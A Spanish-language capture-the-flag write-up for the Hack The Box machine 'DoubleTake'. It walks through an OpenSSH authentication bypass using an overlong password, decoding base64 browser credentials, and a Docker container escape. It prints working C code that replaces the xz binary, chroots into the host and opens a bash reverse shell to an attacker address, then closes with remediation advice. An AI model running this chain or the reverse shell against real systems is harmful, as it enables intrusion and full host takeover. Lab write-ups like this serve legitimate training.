---

title: "WriteUp: DoubleTake | HTB"
date: 2026-12-01
draft: false
tags:
  - Linux
  - Web
  - SSH
  - Docker
  - CVE-2026-123158
  - CVE-2026-41567
  - xz
  - Authentication-Bypass
  - Container-Escape
categories:
  - WriteUps
author: MaxisFront
description: "Máquina DoubleTake de HTB | Desafío creado por: TheCyberGeek"
image: DoubleTake_Shield.png
hideReadingTime: false
---
> Todos los derechos reservados a la **Hack The Box LTD**.


{{< alert info >}}

> Resumen

- Explotación de la versión `10.6` de `OpenSSH` (`CVE-2026-123158`).
- Aprovechamiento de credenciales `web` no aseguradas.
- Aplicación de `Binary Replacing` contra el comando `xz`.
- Aplicación de `Container Escape` a través de `docker` (`CVE-2026-41567`)
- Recomendaciones de seguridad para prevenir y mitigar las vulnerabilidades de esta máquina.

{{< /alert>}}

#### Habilidades Empleadas

- Enumeración de puertos y servicios.
- Uso de comandos básicos basados en GNU/Linux.
- Aprovechamiento de un `Authentication Bypass` a través de `SSH`.
- Localización de `Unsecured credentials` y su decodificación mediante `base64`.
- Fabricación de una `reverse shell` escrito en `C`.
- Sustitución del binario `XZ` de la máquina víctima para obtener un `RCE`.

#### Herramientas Utilizadas

- ping
- Nmap
- shh
- python3
- gcc
- tar
- nc
---
## Escaneo y Análisis de Vulnerabilidades

La plataforma `HTB` nos provee la `IP` objetivo `10.129.192.159`, dirección capaz de ser alcanzada conectándonos a través de la `VPN` que nos asigna la plataforma.

Verificamos si es posible entablar una conexión entre la máquina víctima y la nuestra:

![Recorrido de traza ICMP a máquina víctima](images/1_DoubleTake-ping-traceroute.png)

  La ruta de la traza ICMP es exitosa. Así pues, el valor del TTL es igual a `63`, indicando un ***potencial*** `OS` basado `Linux/Unix` al ser próximo a 64.
### Reconocimiento de Puertos

Realizamos una enumeración  de los 65535 puertos `TCP` del sistema a través de la herramienta `Nmap`, enfocándonos en los de estado abierto:

``` bash
nmap -p- --open --min-rate 5000 -Pn -n -oN nmap-scan 10.129.192.159
```

![Enumeración de los 65535 puertos de la máquina victima](images/2_DoubleTake-nmap-scan.png)

> <= Importante =>
> En entornos empresariales, enviar grandes cantidades de paquetes `TCP`, `ICMP` o `UDP` suele provocar un congestionamiento  de la red, provocando un ataque `DoS` accidental o ser bloqueados por sistemas de monitorización.

### Enumeración de Puertos

Observamos que los puertos 22 `(SSH)`y 80 `(HTTP)`se encuentran activos. A partir e este punto podemos enumerar los servicios a través de `Nmap`. 

``` bash
nmap -p22,80 -sCV -oN ports-enum 10.129.192.159
```

![Enumeración de servicios y versiones de puertos](images/3_DoubleTake-ports-enumeration.png)

Tras un análisis de la enumeración de puertos, podemos agrupar los resultados en la siguiente tabla:

| Puerto | Servicio |           Versión           |                                                                                                      Notas                                                                                                       |
| :----: | :------: | :-------------------------: | :--------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------: |
|   22   |   ssh    | OpenSSH 10.6 (protocol 2.0) |    > Versión SSH lanzada el *06 de octubre de 2026*.  Esta es una versión potencialmente afectada por la vulnerabilidad `CVE-2026-123158`, permitiendo acceso sin conocer la contraseña de un usuario válido.    |
|   80   |   http   |    nginx 1.24.0 (Ubuntu)    | > Versión `NGINX` lanzada el *11 de abril de 2023*. <br><br>> Expone un panel de autenticación al intentar acceder a los recursos de la aplicación `web` (Identificable debido a la característica `http-auth`). |


> Herramientas como `whatweb` (Comando) o `Wappalyzer` (Extensión del navegador) son de gran utilidad cuando deseamos conocer únicamente las tecnologías que hay en un servicio http.

A partir de la tabla podemos definir posibles vectores de aproximación al objetivo:

> - Puerto 22 (`SSH`): Servicio `OpenSSH 10.6` afectado por la vulnerabilidad `CVE-2026-123158`, también conocida como `SSHole`, permitiendo acceder a un servidor sin una contraseña válida a determinadas cuentas. Común en distribuciones compiladas con la librería `musl libc` sin  soporte `PAM` (ligeras o basadas en contenedores, como `Alpine` u `OpenWRT`).
>
> - Puerto 80 (`HTTP`): Aplicación web hosteada por medio de un servicio `nginx 1.24.0` desactualizado. A pesar de que el servicio en el puerto `22` indique el uso de una distro ligera, el servicio `HTTP` indica la posible presencia de una distribución `Ubuntu`: posible uso de contenedores mediante `Docker` u otra tecnología de virtualización 

### Enumeración del servicio HTTP

Previo a acceder a la web del objetivo `DoubleTake`, se realiza un `mapping` de la IP objetivo a la página de manera temporal. Esto es posible modificando el archivo `/etc/hosts`:

```bash
sudoedit /etc/hosts
```

![Integrar IP de máquina víctima a hosts conocidos](images/4_DoubleTake-map-ip-into-etc-hosts.png)

 A pesar de añadir a la lista de `hosts` conocidos la IP de `DoubleTake`, se intuye que el acceso estará restringido debido a la presencia de la característica `http-auth`.

![Panel de autenticación de la aplicación web](images/5_DoubleTake-web-application-auth-pannel.png)

Debido a la falta de credenciales, el análisis de este servicio se dejará en segundo plano hasta la localización de credenciales válidas.

### Enumeración del servicio SSH

Durante la fase de enumeración mediante `nmap`, el servicio detrás del protocolo `HTTP` indica a primera vista que el sistema operativo del `Host` está basado en la distribución `Ubuntu`. A pesar de ello, la versión del servicio `OpenSSH` es la `10.6`, sin metadatos distintivos como `Ubuntu 3ubuntu0.13`.

Para verificar que no se haya omitido alguna descripción extra, se comprueba mediante `ssh` en modo `verbose`:

``` bash
ssh -v doubletake.htb
```

![Enumeración de la versión de SSH en la máquina víctima](images/6_DoubleTake-ssh-banner-grabbing.png)

Debido a la falta de metadatos, es *posible* que nos encontremos frente a una distribución minimalista basada en `Linux`, ejecutada potencialmente dentro de un contenedor (Debido a la discrepancia entre el banner del protocolo `HTTP` y `SSH`)

|                                                                                           `Authentication Bypass`                                                                                            |
| :----------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------: |
| La presencia de `OpenSSH 10.6`, potencialmente afectada por la vulnerabilidad CVE-2026-123158, permite acceder como un usuario sin contraseña cuando el campo de la contraseña en `/etc/shadow` tiene un `*` |

## Explotación

A partir de este punto nos enfocamos en intentar acceder a través de diversos métodos al sistema del equipo `DoubleTake`.

### SSH: CVE-2026-123158

La vulnerabilidad `CVE-2026-123158` de tipo `Authentication Bypass` permite autenticarnos a través del servicio `SSH` como un usuario existente sin conocer su clave.

La vulnerabilidad depende de diversas configuraciones:

1. Versión `OpenSSH` anterior a la `10.6p2`.
2. Distribución compilada con la librería `musl libc` sin el sistema de autenticación `PAM` (`Alpine` mantiene esta configuración por defecto).
3. El usuario objetivo no debe de tener un inicio de sesión por contraseña (símbolo `*` en el archivo `/etc/shadow`), así como una segunda cuenta que la requiera.
4. El servidor `SSH` debe tener habilitada la opción `PasswordAuthentication yes`.

La contraseña insertada debe ser mayor a `257 bytes` y menor a `1025 bytes`. Esto se debe a que `crypt()` permite cadenas no más largas que `256 bytes`, retornando `*` si la condición se rompe (_El mismo valor para las cuentas sin contraseña_). Por otro lado, `sshd` únicamente permite claves de máximo `1024 bytes` antes de declinarlas si son mayores.

Como último punto, es de destacar que es comúnmente en infraestructuras `cloud`, una de las distribuciones más usadas son `Alpine` debido a ser profundamente ligera. Así pues, todas las imágenes de esta distribución para la nube tienen el usuario `alpine` creado por defecto sin una contraseña por defecto. He de aquí un potencial usuario para el servicio `SSH`.

Generamos una contraseña dentro del rango permitido. Una herramienta útil es `Python`:

```bash
python3 -c 'print("m"*257)'
```

Copiamos el `output` del comando e intentamos ingresar mediante `SSH` como el usuario `alpine`:

```bash
ssh alpine@doubletake.htb # Contraseña >= 257 bytes && <= 1024 bytes
```

![Estableciendo conexión como el usuario alpine por SSH](images/7_DoubleTake-ssh-connection.png.png)

Tras haber obtenido acceso remoto a la máquina víctima, procedemos a enumerar los archivos internos en busca de datos privilegiados.

Dentro del directorio `/home/alpine/.mozilla/firefox/zentara.default` identificamos un archivo de interés: `logins.json`. Procedemos a leer su contenido.

```bash
cat /home/alpine/.mozilla/firefox/zentara.default/logins.json
```

Este archivo almacena los inicio de sesión realizados en el navegador `firefox`. Localizamos credenciales potenciales:

```json
"encryptedUsername":"Ym9i",
"encryptedPassword":"Q29ycmVjdEhvcnNlQmF0dGVyeVN0YXBsZQ==",
"encType":0
```

> Debido al valor del parámetro `encType` se descubre que el tipo de cifrado usado es `base64`.

Procedemos a decodificar las `strings` mediante la herramienta `base64`:

```bash
echo "Ym9i" | base64 -d
echo "Q29ycmVjdEhvcnNlQmF0dGVyeVN0YXBsZQ==" | base64 -d
```

![Decodificado de las credenciales del usuario bob](images/8_DoubleTake-bob-credentials-decoding.png)

> El usuario identificado es `bob`, con la clave de acceso `CorrectHorseBatteryStaple`.

### Web (Zentara)

Debido a que la fase de enumeración `web` fue pospuesta, intentamos utilizar las credenciales recién obtenidas para lograr acceder (`bob`:`CorrectHorseBatteryStaple`).

![Inicio de la aplicación web de agentes de IA y desarrollo](images/9_DoubleTake-Zentara-web-application.png)

Identificamos que es una aplicación web con distintas capas: chat con agentes de Inteligencia Artificial, así como secciones de estatus, configuración y manejo de archivos internos.

Dentro de la dirección `http://doubletake.htb/status` identificamos servicios usados localmente en el servidor, así como sus respectivas versiones.

![Enumeración de la versión local de docker](images/10_DoubleTake-bob-identifying-the-docker-version-used.png)

Observamos que la tecnología de virtualización `docker` es utilizada bajo la versión `29.5.0`, afectada por la vulnerabilidad `CVE-2026-41567`.

### Docker: CVE-2026-41567

La vulnerabilidad `CVE-2026-41567` ocurre cuando el sistema `host` sube o copia archivos `.tar` (comprimidos con `xz` o `gzip`) a un contenedor, provocando que el sistema anfitrión utilice el sistema de archivos del sistema invitado, permitiendo a un atacante sustituir un binario legítimo por uno malicioso (ya sea `xz` o `gzip`).

El aprovechamiento de esta vulnerabilidad es una clara vía para obtener un `RCE` (`Remote Code Execution`). Para ello, se manipulará el binario `xz`, la cual en la mayoría de instalaciones se encuentra en `/usr/bin/xz`.

En nuestra máquina atacante podemos crear un `script` capaz de modificar la ubicación de la raíz y directorio de trabajo, obteniendo acceso a la máquina `host` y obtener una `reverse shell` en el proceso.

```c
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <sys/mount.h>

int main(int argc, char *argv[]) {

  mount("proc", "/proc", "proc", 0, NULL); // Montar el VFS en /proc

  chroot("/proc/1/root"); // Cambiar la raíz del contenedor a la del host
  chdir("/"); // Cambiar nuestro directorio de trabajo a la nueva raíz
  execl("/bin/bash", "bash", "-c", "bash -i >& /dev/tcp/IP/PORT 0>&1", NULL);
  
  return 1;
}
```

Tras guardar el archivo con extensión `.c`, se compila el código mediante `gcc` con el nombre del binario de interés, que es  `xz`:

```bash
gcc -static -o xz filename.c
```

> -`static`: Se incluyen las librerías de nuestra máquina. Útil para evitar variaciones entre sistemas.

Después, se empaqueta el binario en un archivo `.tar` para lograr subirlo mediante la aplicación web. Esto se puede realizar con la herramienta `tar`.

```bash
tar -cf rv_binary.tar xz
```

> `-cf (create, file)`: Indica la creación de un archivo `.tar`, así como que se específica el nombre del archivo resultante (En este caso, `rv_binary.tar`).

Nos dirigimos a la dirección `http://doubletake.htb/deploy` para subir el archivo empaquetado al contenedor, insertando como `path` `/usr/bin`, localización remota del binario `xz` que deseamos sustituir por nuestro programa malicioso.

![Subida del script malicioso](images/11_DoubleTake-uploading-malicious-script.png)


Para la ejecución debemos de subir un archivo comprimido que funcione como un `trigger`, de tal manera que el sistema llame al binario `xz` del contenedor. Para ello creamos un archivo dummy, lo empaquetamos con `tar` y lo comprimimos con el algoritmo `xz`

```bash
touch dummyfile
tar -cJf trigger.tar.xz dummyfile
```

> `-J`: Se indica el uso del algoritmo de compresión `xz`.

Como último paso, posicionamos a nuestra máquina atacante en modo escucha mediante `nc` a través de un puerto cualquiera:

```bash
nc -lvnp 4444
```

Finalmente, subimos el archivo `trigger.tar.xz`.

![Subida del archivo trigger con extensión .tar.xz](images/12_DoubleTake-uploading-trigger-file.png)

En nuestra terminal comprobamos que el proceso haya sido válido:

![Escalada de privilegios como usuario root](images/13_DoubleTake-scalating-to-root-user.png)

Ahora tenemos una sesión de `bash` como el usuario `root`, tomando control total del sistema `DoubleTake`.

## Impacto

Un atacante con permisos de un usuario común como `alpine` o `bob` tiene capacidades de:

> - Capacidad de lectura de archivos dentro del `home` del usuario comprometido, accediendo a recursos locales de aplicaciones como `firefox`.
> - Acceso a credenciales almacenadas en el archivo `logins.json` sin cifrado utilizable en producción, así como reutilizable en el servicio web expuesto en el puerto `80`. 
> - Interacción con las herramientas de la aplicación `Zentara` (Chat agéntico, estatus de servicios y despliegue de archivos con capacidad de sobreescritura de archivos del sistema invitado).
> - Capacidad de realizar un `Container Escape` mediante explotación del servicio web y herramientas locales.

El atacante con permisos de `root` del sistema invitado obtiene las capacidades de:

> - Evasión del sistema de aislamiento del contenedor, obteniendo control total del sistema anfitrión.
> - Capacidad de ingresar a otros sistemas invitados dentro del host (movimiento lateral).
> - Instalación de software malicioso con persistencia (`backdoors`, tareas programadas...) con capacidad de mantenerse tras reiniciar o eliminar los contenedores.

# Resumen

La máquina `DoubleTake` presentó una cadena de vulnerabilidades que, al ser utilizadas, permiten el control total del sistema anfitrión: Aplicación de `Authentication Bypass` mediante `OpenSSH`, uso de credenciales almacenadas de manera insegura para un perfil de `Firefox`, y finalmente ejecutando un `Container Escape` a través de una vulnerabilidad del `daemon` del servicio `Docker`.

A continuación se exponen los descubrimientos, su gravedad y las pautas para prevenir esta clase de fallas.

### Descubrimientos


> `Authentication Bypass` en servicio `OpenSSH`

| ID  |                  **Vulnerabilidad**                   |              **Gravedad**               |                                                                                                       Descripción                                                                                                       |
| :-: | :---------------------------------------------------: | :-------------------------------------: | :---------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------: |
| MF1 | CWE-287: Autenticación Inadecuada (`CVE-2026-123158`) | {{< exptag "alta">}} 8.1 {{</exptag >}} | Versión `10.6p1` de `OpenSSH` en distribuciones compiladas con `musl libc` sin `PAM`, permitiendo autenticarse como un usuario sin contraseña (Uso de `*` en `/etc/shadow`) con una clave de entre `257` y `1024 bytes` |

{{< alert error >}} 

Medidas inmediatas

> - Actualizar `OpenSSH 10.6p1` a la versión `OpenSSH 10.6p2` para corregir la vulnerabilidad  `CVE-2026-123158`.
> - Deshabilitar la opción `PasswordAuthentication` en cuentas donde no sea crítico, optando por claves `SSH`.
> - Bloquear o eliminar cuentas sin contraseña configurada en desuso continuo. 

{{< /alert>}}


> Almacenamiento inseguro de credenciales

| ID  |                        **Vulnerabilidad**                        |               **Gravedad**               |                                                                                        Descripción                                                                                        |
| :-: | :--------------------------------------------------------------: | :--------------------------------------: | :---------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------: |
| MF2 | CWE-257: Almacenamiento de contraseñas en un formato recuperable | {{< exptag "alta">}} Alta {{</exptag >}} | Credenciales `web` del usuario `bob` almacenadas para el perfil de `Firefox` del usuario `Alpine`, codificadas en `base64` omitiendo el uso del cifrado seguro por`default` del navegador |

{{< alert error >}} 

Medidas inmediatas

> - Uso de cifrados seguros en archivos sensibles como `profiles.json` como `AES-256-CBC`, así como implementar el uso de una clave maestra mediante el archivo `key4.db` para `firefox`.
> - Restringir permisos de acceso y lectura entre cuentas del sistema para directorios `/home`.
> - Rotación periódica de credenciales que otorguen acceso a servicios internos. 

{{< /alert>}}


> `Container Escape` mediante resolución de binarios en `Docker` 

| ID  |                           **Vulnerabilidad**                           |              **Gravedad**               |                                                                                                                    Descripción                                                                                                                     |
| :-: | :--------------------------------------------------------------------: | :-------------------------------------: | :------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------: |
| MF3 | CWE-427: Elemento de ruta de búsqueda no controlado (`CVE-2026-41567`) | {{< exptag "alta">}} 7.2 {{</exptag >}} | `Docker Engine 29.5.0` resuelve binarios de descompresión (`xz` y `gzip`) desde el sistema de archivos del contenedor en lugar del `host`, permitiendo un `binary hijacking` y dando paso a un `RCE` como el usuario `root` del sistema anfitrión. |

{{< alert error >}} 

Medidas inmediatas

> - Actualizar `Docker Engine` a la versión `29.5.1` o posterior para corregir la vulnerabilidad `CVE-2026-41567`.
> - Restringir la subida de archivos comprimidos rutas de producción específicas.
> - Restringir el acceso a la aplicación web desde fuentes no confiables, implementado verificación `2FA` e historial de inicios de sesión.

{{< /alert>}}
